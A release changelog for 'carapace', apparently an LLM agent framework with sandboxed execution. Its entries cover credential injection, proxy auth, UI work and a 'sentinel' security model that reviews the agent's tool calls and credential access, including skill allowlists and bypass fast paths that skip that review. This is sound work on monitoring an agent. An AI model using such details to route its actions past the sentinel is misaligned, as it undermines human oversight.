- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`138a9f5`](https://github.com/thiesgerken/carapace/commit/138a9f5d1b83d7beccd523cf8ad569cbeba936dc))

### ✨ Features


- ✨ feat: improve skill activation display
  ([`731ca74`](https://github.com/thiesgerken/carapace/commit/731ca746635a32015a96319acf370fc750c9f977))

- ✨ feat: support yaml secret files
  ([`cfed72c`](https://github.com/thiesgerken/carapace/commit/cfed72cd429d9f7d1dcc8935529a904a2e854bfd))

- ✨ feat: show credential names in UI
  ([`b9d6191`](https://github.com/thiesgerken/carapace/commit/b9d619151b39ca865fe6cc2532ea3bebd3cd358d))

## v0.82.1 (2026-04-12)


### Other


- todo
  ([`ace8b98`](https://github.com/thiesgerken/carapace/commit/ace8b9803f963ffea472a70b96f5af4b58ddbe35))

### 🐛 Bug Fixes


- 🐛 fix: proxy auth for git clone in sandbox
  ([`a066115`](https://github.com/thiesgerken/carapace/commit/a0661159eb151967980e23589734d581124fc8ac))

  - Return 407 with Proxy-Authenticate header when no credentials are
    provided, so curl/git retries with embedded proxy credentials
  - Replace invalid https.proxy git config with http.proxyAuthMethod=basic
    to send Proxy-Authorization immediately without anyauth negotiation

## v0.82.0 (2026-04-12)


### ✨ Features


- ✨ feat: base64 decoding for skill credential injection
  ([`ad492e9`](https://github.com/thiesgerken/carapace/commit/ad492e9c2e688a42cbac9af0f329246e100fa66b))

  - Add `base64` field to SkillCredentialDecl (default: false)
  - Decode base64-encoded vault values before env_var and file injection
  - Pass decoded value directly in context_file_creds tuple instead of
    re-fetching from cache, ensuring single decode per exec
  - Document field in model, docs/skills.md, docs/credentials.md,
    and create-skill SKILL.md
  - Add tests for base64 flag serialization roundtrip

## v0.81.0 (2026-04-12)


### ✨ Features


- ✨ add kubectl to sandbox image, use trixie image directly
  ([`391172b`](https://github.com/thiesgerken/carapace/commit/391172b99ec2e8b08451578b1ae2308754edfb60))

## v0.80.0 (2026-04-12)


### ✨ Features


- ✨ feat: stream LLM thinking/reasoning content to web UI
  ([`3418e12`](https://github.com/thiesgerken/carapace/commit/3418e125561cfa6af3a9e953537f22f3c55a6b13))

  - Add ThinkingChunk WS message type and Done.thinking field
  - Capture ThinkingPart/ThinkingPartDelta events in agent loop
  - Broadcast thinking tokens via SessionSubscriber protocol
  - Persist thinking as separate history event per turn
  - Render thinking as collapsible badge in frontend (auto-collapse on finish)
  - Make thinking capability configurable per model (default: enabled)
  - No-op for Matrix/CLI channels

## v0.79.1 (2026-04-12)


### ⚡ Performance


- ⚡ perf: use granular HTTP timeouts for LLM requests
  ([`c4a41f4`](https://github.com/thiesgerken/carapace/commit/c4a41f40f531a2830e72074439b3581e2e4b9bff))

  Set connect=15s, read=300s, write=15s, pool=60s instead of a blanket 60s timeout. This avoids premature read timeouts on slow reasoning models while detecting dead hosts faster.

## v0.79.0 (2026-04-12)


### ✨ Features


- ✨ feat: clarify skill credential/domain grants in sentinel prompt
  ([`7273a8e`](https://github.com/thiesgerken/carapace/commit/7273a8e9648c7756dc1665e27630ce4f3d2e9693))

  - Add paragraph to sentinel system prompt explaining that use_skill
    declared_domains and declared_creds come from the skill's carapace.yaml
    manifest, not from the agent itself
  - Rename requested_creds/requested_domains → declared_creds/declared_domains
    in use_skill gate args for clearer sentinel presentation

### 🐛 Bug Fixes


- 🐛 fix: clear loading spinner for credential_access tool calls
  ([`f309326`](https://github.com/thiesgerken/carapace/commit/f30932655a54060ea32bdff17c01a5e320592d5a))

## v0.78.0 (2026-04-12)


### 🐛 Bug Fixes


- 🐛 Include weekday in agent session date.
  ([`442f448`](https://github.com/thiesgerken/carapace/commit/442f448f5b8f70fa1c9e2e50e48e8a75783bcf33))

  Session Info now shows the locale weekday with the ISO calendar date. Tests assert the formatted date string appears in the built prompt.

  Made-with: Cursor

### ✨ Features


- ✨ feat: configurable limit for tool outputs
  ([`898942c`](https://github.com/thiesgerken/carapace/commit/898942c66d4dbbf1f0479cde17864abe5187f8bf))

  Add agent.tool_output_max_chars (default 16_000; 0 disables). Truncate before returning to the model and mirroring to tool_result_callback.

  Made-with: Cursor

- ✨ Include today's date in the agent system prompt.
  ([`e0c3f54`](https://github.com/thiesgerken/carapace/commit/e0c3f5434c5b6d921f446adf13c269d5200e18e4))

  Session Info now lists the server-local calendar date (ISO YYYY-MM-DD) so the model can reason about recency without a time component. Tests assert the current date appears in the built prompt.

  Made-with: Cursor

## v0.77.0 (2026-04-12)


### ✨ Features


- ✨ feat: bundle web and wikipedia skills as built-in assets
  ([`fd49b5a`](https://github.com/thiesgerken/carapace/commit/fd49b5af1f8d74f82c6a12023a3b101e48c1c489))

### Other


- 📝 docs: clarify context parameter usage in create_agent function
  ([`df1e0b2`](https://github.com/thiesgerken/carapace/commit/df1e0b2f01fcf85bda007243ab042bf0b215a251))

## v0.76.1 (2026-04-12)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`4a8441f`](https://github.com/thiesgerken/carapace/commit/4a8441f28acce8084a4ede693c48d4c409a273c0))

## v0.76.0 (2026-04-12)


### 🐛 Bug Fixes


- 🐛 fix: mock mark_credential_notified in sandbox credentials audit test
  ([`425b342`](https://github.com/thiesgerken/carapace/commit/425b342195da7b7b97bb5e2fbf49c7b17ab547d9))

  The MagicMock default (truthy) caused the credential notify suppress callback to skip logging, making the test always fail.

- 🐛 fix: serialize sentinel evaluations and gate title generation behind LLM semaphore
  ([`1d9a2e6`](https://github.com/thiesgerken/carapace/commit/1d9a2e61f248704718811be3680f8188b2998aae))

  Add asyncio.Lock to Sentinel so concurrent tool calls are evaluated one at a time, preventing LLM flooding and _message_history races.

  Gate _generate_title behind _llm_semaphore so fire-and-forget title generation doesn't overlap with agent turns.

### ✨ Features


- ✨ feat: update bundled skills to package layout with entrypoints
  ([`7c01eb3`](https://github.com/thiesgerken/carapace/commit/7c01eb3c7ca537aa75c46661490f3484041a5f6f))

  - create-skill: add carapace.yaml schema docs, teach src-layout with
    [project.scripts] entrypoints instead of scripts/ flat files
  - example: convert from scripts/hello.py to src/example_skill/ package
    with CLI entrypoint, update pyproject.toml with build config

### Other


- scale to 0 again
  ([`9dd16ac`](https://github.com/thiesgerken/carapace/commit/9dd16ac2ec3e64f69fb9686542bc8817ec96ae60))

- 📋 docs: plan image handling
  ([`1e0b777`](https://github.com/thiesgerken/carapace/commit/1e0b7772837402966cabc9d9e99528d7019ba524))

- 📋 docs: dev docker compose changes
  ([`27236e5`](https://github.com/thiesgerken/carapace/commit/27236e53f5e7546e12f99e8dfc975be72f183582))

## v0.75.2 (2026-04-11)


### 🐛 Bug Fixes


- 🐛 fix: copy assets using shutil to make binaries work as well
  ([`51dcb4a`](https://github.com/thiesgerken/carapace/commit/51dcb4a13c259b86b4c77bdc1f0aef4cf973443c))

## v0.75.1 (2026-04-11)


### Other


- chore: update package versions in uv.lock
  ([`6e4fc37`](https://github.com/thiesgerken/carapace/commit/6e4fc37a729173a6b9a7eba91782669afee46468))

  - Updated anthropic from 0.88.0 to 0.94.0
  - Updated boto3 from 1.42.82 to 1.42.88
  - Updated botocore from 1.42.82 to 1.42.88
  - Updated click from 8.3.1 to 8.3.2
  - Updated cohere from 5.21.1 to 6.1.0
  - Updated cryptography from 46.0.6 to 46.0.7

- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`babb304`](https://github.com/thiesgerken/carapace/commit/babb3045b27e298cf359c81dbe48e092b0ef0fc7))

## v0.75.0 (2026-04-11)


### 🐛 Bug Fixes


- 🐛 fix: tool_call_callback invocation
  ([`9d94aa6`](https://github.com/thiesgerken/carapace/commit/9d94aa6b4a533ed001358974a1b5b36a438547a2))

- 🐛 fix: keep skill credential cache on sandbox create rollback
  ([`8ab4fc6`](https://github.com/thiesgerken/carapace/commit/8ab4fc6b70ea86fd1ba444527a7172320f1c3b8c))

  _cleanup_tracking must not drop _credential_cache: values come from use_skill and survive transient ensure_session failures. destroy_session still purges the cache.

  Made-with: Cursor

- 🐛 fix: clean up session data on sandbox manager teardown
  ([`eb46b33`](https://github.com/thiesgerken/carapace/commit/eb46b334f7641c42faa2fa33be0f08fa6c43812e))

  Removed credential cache and current contexts from session cleanup to ensure proper resource management.

- 🐛 fix: hide credential approval card for auto-approved credentials in history
  ([`09c8fca`](https://github.com/thiesgerken/carapace/commit/09c8fca5621ebc24ef442ae233d27aeb61fa71d6))

- 🐛 fix: notify credential injection at exec time, not use_skill
  ([`5f1dbda`](https://github.com/thiesgerken/carapace/commit/5f1dbdae9904d99b666acf76b69b125329198812))

  Credential UI entries (with "skill" badge) now appear when credentials are actually injected into an exec via contexts, rather than when they are cached during use_skill. The sentinel action-log entries from use_skill are preserved so the security agent stays aware of skill-declared credentials.

### Other


- add ruff to dev deps
  ([`756c5be`](https://github.com/thiesgerken/carapace/commit/756c5bec86a74e0114730630c3304bc03a2b78f8))

- fix: align credential dedupe with action log and audit
  ([`c9bfea1`](https://github.com/thiesgerken/carapace/commit/c9bfea1cc337e719744e28865cfbac87986cc159))

  Apply per-exec mark_credential_notified via SessionSecurity before record_credential_access writes the action log or audit file, and before notify_credential_decision emits UI. Remove duplicate check from the engine credential callback so the vault path is consumed once per notification.

  Made-with: Cursor

- fix: dedupe skill credential UI notify with sandbox API access
  ([`45d8e81`](https://github.com/thiesgerken/carapace/commit/45d8e818ae630715adb582ee6e91f0fb6b361d13))

  Run context-scoped credential injection notifications inside _exec via after_exec_credential_notify, before _exec_notified_credentials is cleared, so mark_credential_notified still suppresses duplicates when ccred ran during the same exec. Add regression tests.

  Made-with: Cursor

- fix(web): pair escalation requests with decisions across interleaved history
  ([`18bcc22`](https://github.com/thiesgerken/carapace/commit/18bcc22d4f3198dacbe9d7a5f8a68729a3145b33))

  Scan forward by request_id instead of only history[i+1] so resolved domain/git/credential approvals do not render as pending or allow duplicate escalation responses when other events appear between request and decision.

  Made-with: Cursor

- fix(agent): bullet-prefix every line of use_skill status output
  ([`17e2565`](https://github.com/thiesgerken/carapace/commit/17e25658876fece7ce0ed4ba133d779377094b26))

  Multi-line cred_msg from _cache_skill_credentials was a single status_lines entry, so only the first line received the "- " prefix. Split sandbox_msg and cred_msg with splitlines() so each line is its own bullet.

  Made-with: Cursor

- refactor: share context_grants /session payload builder
  ([`467b625`](https://github.com/thiesgerken/carapace/commit/467b625e25dfe62cdd6ff2cff3afcda8d4f3cd56))

  Extract context_grants_session_summary() in models.py and use it from SessionEngine and Matrix slash commands. Add a unit test for the helper and align credential-cache test with _cleanup_tracking clearing the cache.

  Made-with: Cursor

- fix: persist contexts on history tool_call events
  ([`c0ccbd5`](https://github.com/thiesgerken/carapace/commit/c0ccbd594f15e2acf58132559fb0f128c97cfb94))

  Add contexts to HistoryMessage so the REST history API matches WebSocket tool_call payloads. Session events now store top-level contexts when present in args; a model validator backfills from args for legacy rows. History fallback from model messages copies contexts from ToolCallPart args.

  Made-with: Cursor

- fix(web): show escalation cards only while pending
  ([`c8c502f`](https://github.com/thiesgerken/carapace/commit/c8c502f86ab87840a895562fa8ef2300f54b81e4))

  - Reconstruct history without domain, git push, or credential approval
    cards once a matching decision exists; tool rows carry the outcome.
  - On live response, remove those cards instead of a dimmed resolved state.
  - Add optional contexts to HistoryMessage for tool_call history parsing.

  Made-with: Cursor

- 📋 docs: better frontend readme
  ([`c05b3b4`](https://github.com/thiesgerken/carapace/commit/c05b3b4dd09be9f3b7a48261faf616dcbe8f4b7b))

- fix(sandbox): update domain notify callback to include approval context
  ([`244871d`](https://github.com/thiesgerken/carapace/commit/244871d4ce3b95bdec47170512ece301cadc37e7))

- fix(tools): improve formatting of credential and skill activation messages
  ([`ab24529`](https://github.com/thiesgerken/carapace/commit/ab24529431a065a6100ec5d23cc7ce0d63ca1a31))

- fix(server): improve context grant handling in credential fetch
  ([`4c0ed01`](https://github.com/thiesgerken/carapace/commit/4c0ed01e11b0cf5761cd0162c8a97b3178516db1))

  - Refactor credential fetching logic to directly access context grants by name, enhancing clarity and performance.
  - Ensure that only valid grants are checked against vault paths, preventing unnecessary iterations.

  Made-with: Cursor

- fix(sandbox): broaden exception handling for credential file deletion
  ([`e8b55c4`](https://github.com/thiesgerken/carapace/commit/e8b55c4b938c2138ba4e9d8ef38337bc44f340ab))

  - Change exception handling in SandboxManager to catch all exceptions during credential file deletion, ensuring that cleanup failures do not obscure the original execution errors.
  - Log a warning when deletion fails, maintaining clarity in error reporting.

  Made-with: Cursor

- fix(sandbox): deny skill-context credential fetch when security is unset
  ([`3f4d97c`](https://github.com/thiesgerken/carapace/commit/3f4d97c606e8ea631463c64d9f04cf18871f18c6))

  The skill fast path previously returned vault values without recording when active.security was None. Align with list/sentinel paths: return 403 Session not initialized and always record after security is confirmed.

  Made-with: Cursor

- fix(session): reinject skill file creds via context_grants
  ([`0bde194`](https://github.com/thiesgerken/carapace/commit/0bde1947d7aed8b788000cedba41491fb1e9dab1))

  Gate credential re-injection on the skill's ContextGrant vault paths instead of removed approved_credentials, and scope paths per skill.

  Add regression test for active and disk-loaded session state.

  Made-with: Cursor

- 🔇 fix: dedupe domain and credential UI notifications per exec
  ([`72200aa`](https://github.com/thiesgerken/carapace/commit/72200aa94712183b4499329bd32fe5a6b73e3177))

- add a test for reinjection
  ([`9a473d6`](https://github.com/thiesgerken/carapace/commit/9a473d609a2e36fc3d25a925ca7250ef3498cba5))

- 🔥 refactor: remove approved_credentials from session surface
  ([`0f75b26`](https://github.com/thiesgerken/carapace/commit/0f75b268dc45d7135695cfb37ab1eff505b82c78))

  Replace approved_credentials on SessionState with context_grants summary in /session command. The new output shows per-skill domains, vault_paths (metadata only), and cached credential count.

  - Remove approved_credentials field from SessionState and now()
  - Rewrite _get_approved_credential_paths to derive from context_grants
  - Update /session in engine.py, CLI, and Matrix channel
  - Remove unused _format_credentials and _credential_name helpers
  - Update tests and docs

- update docs
  ([`b9e690d`](https://github.com/thiesgerken/carapace/commit/b9e690d47063994c69d163cd5a4bb70008d7148d))

- 📋 docs: websocket messages
  ([`fd5da2e`](https://github.com/thiesgerken/carapace/commit/fd5da2e21078081d3887993751551eac8a3959bd))

### ✨ Features


- ✨Merge pull request #64 from thiesgerken/feat/context-scoped-skill-allowlists
  ([`c258670`](https://github.com/thiesgerken/carapace/commit/c258670bfa5169e68b6e3955615729067c95920f))

- ✨ Context-scoped skill allowlists
  ([`c258670`](https://github.com/thiesgerken/carapace/commit/c258670bfa5169e68b6e3955615729067c95920f))

- ✨ feat: show skill domains and credentials in expanded use_skill card, clean up summary
  ([`0a34122`](https://github.com/thiesgerken/carapace/commit/0a341222b2d19e88f7df0c79ab392f8e5358f3cd))

- ✨ feat: add per-tool Lucide icons to tool-call badges and approval cards
  ([`20d1e6f`](https://github.com/thiesgerken/carapace/commit/20d1e6f077597f624a485b48b9eb875920c8f237))

- ✨ feat: show active contexts in tool call expanded card
  ([`26037c2`](https://github.com/thiesgerken/carapace/commit/26037c22f169475c339ef5c6e123436e357bd4c8))

- ✨ feat: live WS notification for skill credential cache + dedupe tests
  ([`5caf1b0`](https://github.com/thiesgerken/carapace/commit/5caf1b059461f40e6e9c0813628fcf33e99760b6))

- ✨ feat: add record_credential_access helper, always register context_grant
  ([`e0529c2`](https://github.com/thiesgerken/carapace/commit/e0529c2b5a69b41a12acb19c10feb0faec96b540))

  - Add SessionSecurity.record_credential_access() that combines action log,
    audit log, and UI notification in a single call
  - Use the helper in server.py skill fast path (was missing action log entry),
    list_credentials endpoint, and evaluate_credential_with
  - Move context_grant creation outside the domains/creds guard in use_skill
    so every activated skill gets a grant registered

- ✨ feat: context-scoped skill allowlists
  ([`ebb8146`](https://github.com/thiesgerken/carapace/commit/ebb81465c322376e12a88db24c88ae28a2987418))

  Replace session-wide domain/credential approvals with context-scoped grants keyed by skill name. Every credential access goes through the sentinel except when covered by an activated skill under matching contexts. Emit proxy and credential events to the UI for full visibility, including denied requests.

  Changes:
  - Add ContextGrant model and context_grants field on SessionState
  - Extend ApprovalSource with 'skill' and 'bypass' literals
  - Rewrite use_skill to register context grants (not session-wide injection)
  - Add credential value cache to SandboxManager (per-exec, not permanent)
  - Thread contexts parameter through exec tool and sandbox stack
  - Per-exec file credential write/delete lifecycle
  - Domain auth fast path with skill/bypass origin tracking
  - Remove session-wide credential short-circuit; sentinel evaluates every access
  - Context fast path in fetch_credential for skill-declared vault paths
  - Frontend: skill (teal), bypass (gray), and deny (red) badge variants
  - 20 new tests for context grants, credential cache, and context tracking
  - Update docs: skills.md, credentials.md, websocket-session.md

### ♻️ Refactoring


- ♻️ refactor: replace inline SVGs with Lucide icons in approval cards
  ([`907a2fa`](https://github.com/thiesgerken/carapace/commit/907a2fa71c02af0aa513dec973779932d7fe3b5c))

- ♻️ refactor: extract _delete_context_file_credentials, widen ContainerGoneError catch
  ([`3d3332f`](https://github.com/thiesgerken/carapace/commit/3d3332f7c313e1839305857a711c1439043f4171))

  - Add _delete_context_file_credentials helper (mirrors _write_context_file_credentials)
  - Move ContainerGoneError catch to wrap both credential file write and exec,
    so a container dying between ensure_session and the credential write is
    handled the same way as one dying during exec
  - Inline delete loop in finally block replaced with helper call

- ♻️ refactor: extract _file_delete_in_container and _write_context_file_credentials helpers
  ([`7bc429a`](https://github.com/thiesgerken/carapace/commit/7bc429a6248a328da9a46b77c8012d2d715f5082))

- ♻️ refactor: derive ContextGrant.vault_paths from credential_decls
  ([`5fea999`](https://github.com/thiesgerken/carapace/commit/5fea999a7a26154635b56d04ceae177ebdf06968))

- ♻️ refactor: extract ApprovalSource alias, fix meta_errors parsing, improve context error message
  ([`687a90c`](https://github.com/thiesgerken/carapace/commit/687a90cc2b534f1bb61c1caa686c669d97fd1b69))

  - Replace 18 inline Literal[...] repetitions with ApprovalSource/ApprovalVerdict
    imports from security.context across engine.py, server.py, ws_models.py
  - Add failed_vault_paths set instead of fragile string splitting on meta_errors
  - Improve unknown contexts error: guide the user to activate skills first

### 💄 UI/UX


- 💄 polish: context grant sentinel format, exec cache warning, cred delete
  ([`02e1ad2`](https://github.com/thiesgerken/carapace/commit/02e1ad29d4cda75087736b0220f2b620bc445e00))

  - Format ContextGrantEntry in sentinel action log (no more [unknown])
  - Prefix exec output when skill credentials are missing from sandbox cache
  - Log rm failures and catch ContainerGoneError only after credential exec
  - Add test for _format_entry(ContextGrantEntry)

  Made-with: Cursor

## v0.74.0 (2026-04-09)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`cea60ea`](https://github.com/thiesgerken/carapace/commit/cea60eab785623c86cc640a52916bfc24cf20380))

## v0.73.0 (2026-04-09)


### ✨ Features


- ✨ feat: add unified diff viewer to str_replace tool details
  ([`14b8112`](https://github.com/thiesgerken/carapace/commit/14b8112386bedd3bcf86059c7c91c007779b2447))

- ✨ feat: add optional title param to exec tool
  ([`4de1f5a`](https://github.com/thiesgerken/carapace/commit/4de1f5a83eb25eebaa23322f25c75c958896506f))

## v0.72.0 (2026-04-09)


### ✨ Features


- ✨ feat: git identity via git config + commit-msg session trailer
  ([`2bcf331`](https://github.com/thiesgerken/carapace/commit/2bcf3318b66eb66ebdee9cedc6f1cb2c27c8bb5d))

  Replace GIT_AUTHOR/COMMITTER env vars with git config inside sandbox containers so %h (hostname) resolves at runtime. Install a commit-msg hook that appends a Carapace-Session trailer to every sandbox commit.

  Default author changed to 'Carapace <carapace@%h>'.

- ✨ feat: titler skips slash lines, truncates user text; add /retitle
  ([`b86402c`](https://github.com/thiesgerken/carapace/commit/b86402c7ed64a92f502fd26f0d3626e47a0c3959))

  Made-with: Cursor

### ⚡ Performance


- ⚡ perf: skip title LLM when using /model bulk switch
  ([`3a42d3b`](https://github.com/thiesgerken/carapace/commit/3a42d3bf4079ff67b2062e3443ba462ae048c813))

  Remove _regenerate_title from /model and /model reset; make _handle_model_all_command synchronous. Drop the test mock that only existed to stub that call.

  Made-with: Cursor

## v0.71.0 (2026-04-08)


### ✨ Features


- ✨ feat: rename /model to /model-agent; /model sets all three roles
  ([`7a5e172`](https://github.com/thiesgerken/carapace/commit/7a5e1723a8aaf323516dd744eee92fb1a7370222))

  /model now shows or updates agent, sentinel, and title together; /model-agent replaces per-session agent-only switching. CLI, Matrix, and web UI handle the new command names and combined /model payload shape.

  Made-with: Cursor

## v0.70.2 (2026-04-08)


### 🐛 Bug Fixes


- 🐛 fix: include ModelRequest instructions in usage input-shape ratios
  ([`043ba5d`](https://github.com/thiesgerken/carapace/commit/043ba5d1f45d5a2e4d1917bdc2d930635ca1af96))

  Agent prompts use pydantic-ai instructions= on ModelRequest, not SystemPromptPart; tiktoken breakdown left system at 0. Append instructions once when the system bucket is still empty after parts.

  Made-with: Cursor

## v0.70.1 (2026-04-08)


### 🐛 Bug Fixes


- 🐛 fix: add retries+output retries to all agents
  ([`9d9f817`](https://github.com/thiesgerken/carapace/commit/9d9f81742cd5b51bf7c0952c2e4e4d3949727a89))

## v0.70.0 (2026-04-08)


### Other


- 📋 docs: add ideas to roadmap
  ([`2d680a9`](https://github.com/thiesgerken/carapace/commit/2d680a9963dce69f0ed5614e3aeb5a2f684a9bf5))

### ✨ Features


- ✨ feat: OpenAI-compatible models, llm module, catalog-only available_models
  ([`d43490c`](https://github.com/thiesgerken/carapace/commit/d43490c3e0f6d2b26381d4da8bbba855f4d5ea6a))

  - Extend AvailableModelEntry with optional id, base_url, api_key; validate OpenAI-only overrides
  - Add carapace.llm (retry client, infer_model_with_retry_transport, make_model_factory)
  - Register-only model ids in factory; resolve infer_model via provider:name not custom id
  - agent.available_models is sole catalog (defaults + validator for model/sentinel/title)
  - Deps.agent_model_id for usage tracking and LLM log labels; fix ModelMessage isinstance
  - Wire model_factory through Sentinel and title generation

  Made-with: Cursor

## v0.69.2 (2026-04-07)


### Other


- docs: adjust roadmap
  ([`6b59c36`](https://github.com/thiesgerken/carapace/commit/6b59c36cadf7f957e4cbbac0d6c14f5cb6d77919))

### 🐛 Bug Fixes


- 🐛 fix: blank line before Matrix /usage context table for HTML render
  ([`476a996`](https://github.com/thiesgerken/carapace/commit/476a996e9519f23df64935051bbb081c317df233))

  Made-with: Cursor

## v0.69.1 (2026-04-07)


### 🐛 Bug Fixes


- 🐛 fix(usage): fix wrong counting of instructions
  ([`d02a144`](https://github.com/thiesgerken/carapace/commit/d02a144fdc81b469483339f985b02d371236fd37))

## v0.69.0 (2026-04-07)


### ✨ Features


- ✨ feat(session): persist resumable partial history on cancellation
  ([`c981c10`](https://github.com/thiesgerken/carapace/commit/c981c10ea3b00aca2022047803f94ef15cca90d8))

  Store message snapshots during turns and trim unresolved tool-call tails before persisting, keeping model and UI histories consistent after cancel or failure.

  Made-with: Cursor

## v0.68.9 (2026-04-07)


### 🐛 Bug Fixes


- 🐛 fix(sandbox): run env-injected commands via bash shell
  ([`3cd2d1e`](https://github.com/thiesgerken/carapace/commit/3cd2d1e7deaa5247a557cfb2ca9ba7a24e35f0ed))

  Wrap env-prefixed Kubernetes exec commands with bash -lc and quote workdir/env values so shell builtins like cd work reliably with credential-injected variables.

  Made-with: Cursor

## v0.68.8 (2026-04-07)


### ♻️ Refactoring


- ♻️Merge pull request #62 from thiesgerken/refactor/structured-tool-approval-metadata
  ([`081cb57`](https://github.com/thiesgerken/carapace/commit/081cb57fe0d1c90a3c826c70e3d84f33c1d3d3df))

- ♻️ refactor: use structured tool approval metadata
  ([`081cb57`](https://github.com/thiesgerken/carapace/commit/081cb57fe0d1c90a3c826c70e3d84f33c1d3d3df))

- ♻️ refactor(frontend): resolve remaining eslint warnings
  ([`b3627bf`](https://github.com/thiesgerken/carapace/commit/b3627bff14924126e21ed86f72c53bd822a3c8e6))

  Stabilize callback dependencies and remove unused values in chat and code-rendering components so frontend lint passes cleanly without suppressing rules.

  Made-with: Cursor

- ♻️ refactor(ui): use structured tool approval metadata
  ([`c1e449b`](https://github.com/thiesgerken/carapace/commit/c1e449b4e427f1c2e6720254135afc97c3b96d53))

  Pass approval source/verdict/explanation as typed fields from security evaluation through websocket/history into the UI, and render badges strictly from structured metadata instead of parsing detail strings.

  Made-with: Cursor

### 💄 UI/UX


- 💄 style(frontend): right-align tool approval badges
  ([`dab4d56`](https://github.com/thiesgerken/carapace/commit/dab4d56d19c7719353ff492a0cbc5d0ea4f3f153))

  Pin the badge/loading container to the right edge of tool call rows so approval badges stay consistently aligned when argument summaries are short or absent.

  Made-with: Cursor

### 🐛 Bug Fixes


- 🐛 fix(server): include approval metadata for credential listing events
  ([`b9ac674`](https://github.com/thiesgerken/carapace/commit/b9ac674b68b4e1b4e63d1b6f8d6cea40279d3c15))

  Emit structured approval_source/verdict/explanation for sandbox credential list notifications so the UI can render the approval badge for listed credentials.

  Made-with: Cursor

- 🐛 fix(frontend): avoid infinite loading without verdict metadata
  ([`4538b9b`](https://github.com/thiesgerken/carapace/commit/4538b9b7a0f83a63203363aa3163471bd9dccf72))

  Only show tool-call loading state when approval_verdict is explicitly allow, so missing metadata does not leave legacy events spinning forever.

  Made-with: Cursor

- 🐛 fix: address PR review feedback on approval metadata
  ([`e2ef222`](https://github.com/thiesgerken/carapace/commit/e2ef222a74fc21ce35ad7dd372867f8a33548981))

  Tighten callback typing and align docs/UI behavior with structured approval metadata so review comments are resolved without relying on fragile detail parsing.

  Made-with: Cursor

- 🐛 fix(frontend): restore lint compatibility and standardize caret ranges
  ([`80a8a76`](https://github.com/thiesgerken/carapace/commit/80a8a76bcdf0c9d2b9e1fe4f035bd0cfb04267c2))

  Pin ESLint to v9 to avoid the eslint-plugin-react crash in lint runs, and scope lint targets/ignores to prevent config and declaration files from triggering rule execution. Also standardize frontend dependency specifiers to caret ranges and set the local pnpm save-prefix for future consistency.

  Made-with: Cursor

### Other


- relock
  ([`d5cd24d`](https://github.com/thiesgerken/carapace/commit/d5cd24dc6924c4992f583f80ebf15093147b43dc))

- ✅ ci: run frontend lint on pull requests
  ([`f337154`](https://github.com/thiesgerken/carapace/commit/f337154060ee6a95e37a64824b52b1ff58050dfd))

  Add a dedicated frontend lint job in CI that installs frontend dependencies with pnpm and executes the lint script to catch UI lint regressions in PRs.

  Made-with: Cursor

- Merge branch 'main' into refactor/structured-tool-approval-metadata
  ([`66fb6fb`](https://github.com/thiesgerken/carapace/commit/66fb6fb8d965633a47a49e888a12f487e47a426f))

## v0.68.7 (2026-04-07)


### 🐛 Bug Fixes


- 🐛 fix(session): sanitize event payloads for safe YAML replay
  ([`cce41c8`](https://github.com/thiesgerken/carapace/commit/cce41c8d6810ac67f400ef15eff8b4ce97db757c))

  Avoid persisting Python object tags in session events by serializing skill credential gate args as JSON-safe data and sanitizing appended events. Add resilient event loading that skips malformed legacy docs instead of crashing turns.

  Made-with: Cursor

## v0.68.6 (2026-04-07)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`4843128`](https://github.com/thiesgerken/carapace/commit/48431280a64283ae56786a1082467176d53e87f8))

## v0.68.5 (2026-04-07)


### 💄 UI/UX


- 💄 polish(frontend): improve tool call phrasing and reload state
  ([`a6e2cf1`](https://github.com/thiesgerken/carapace/commit/a6e2cf170aaf21c7f6399d3e03378192c3fb5ca3))

  Refine tool-call one-liners with clearer action wording/tenses and preserve auxiliary styling, and make history hydration match interleaved tool results so completed calls render correctly after reload.

  Made-with: Cursor

### 🐛 Bug Fixes


- 🐛 fix(session): persist proxy and credential info tool calls
  ([`117058b`](https://github.com/thiesgerken/carapace/commit/117058b519e4d10edda39eae51c27b2a68eae4ce))

  Store `proxy_domain` and `credential_access` info callbacks as tool_call events so they survive session history reloads instead of only appearing in live websocket updates.

  Made-with: Cursor

## v0.68.4 (2026-04-07)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`8ea5f66`](https://github.com/thiesgerken/carapace/commit/8ea5f66243d792183461aee044ac33743676ad8e))

## v0.68.3 (2026-04-07)


### 🐛 Bug Fixes


- 🐛 fix(agent): align done usage with last LLM request
  ([`9297e33`](https://github.com/thiesgerken/carapace/commit/9297e3359475067da1572d4a3da5186cd9059e51))

  Use the last agent request record for done usage tokens so the UI matches the breakdown source, and remove the now-unused token tuple returned by run_agent_turn.

  Made-with: Cursor

- 🐛 fix(frontend): improve date formatting in sidebar component
  ([`6c2412a`](https://github.com/thiesgerken/carapace/commit/6c2412affc3a404b3a3daa3672b89875796577c0))

  Update the date formatting in the sidebar to use German locale settings, ensuring consistent display of day, month, and year. Additionally, clean up the JSX structure for better readability.

## v0.68.2 (2026-04-07)


### 🐛 Bug Fixes


- 🐛 fix(frontend): wrap markdown code lines without horizontal scrolling
  ([`dd7421a`](https://github.com/thiesgerken/carapace/commit/dd7421aa72b96d2b6aa43329e39f788d9629bc85))

  Ensure numbered markdown code lines soft-wrap and disable horizontal scrolling in the markdown code block renderer so long lines remain readable in place.

  Made-with: Cursor

## v0.68.1 (2026-04-07)


### 🐛 Bug Fixes


- 🐛 fix(frontend): stabilize token gauge context cap source
  ([`f8d1990`](https://github.com/thiesgerken/carapace/commit/f8d1990f7ff18156c10c526e69fa4befed8776bc))

  Use the backend-resolved context cap in turn usage payloads so the UI gauge no longer jumps to the 200k fallback when model metadata is temporarily unavailable after reconnects or backend restarts.

  Made-with: Cursor

- 🐛 fix(agent): require skill activation before reading existing skill files
  ([`48a64d3`](https://github.com/thiesgerken/carapace/commit/48a64d31aad5a11f2a6bd3789827cbee9860151f))

  Block `read` access to backend-existing files under `skills/<name>/` until the skill is activated, while still allowing sandbox-only files for skill creation. Also update the roadmap item now covered by this behavior.

  Made-with: Cursor

## v0.68.0 (2026-04-07)


### ✨ Features


- ✨ feat(frontend): refine tool one-liners for natural read/write/replace phrasing
  ([`b516b11`](https://github.com/thiesgerken/carapace/commit/b516b11cafee978d507ccd4562cecfadbf69d115))

  - Derive read summaries from separator-split output and emitted line count.
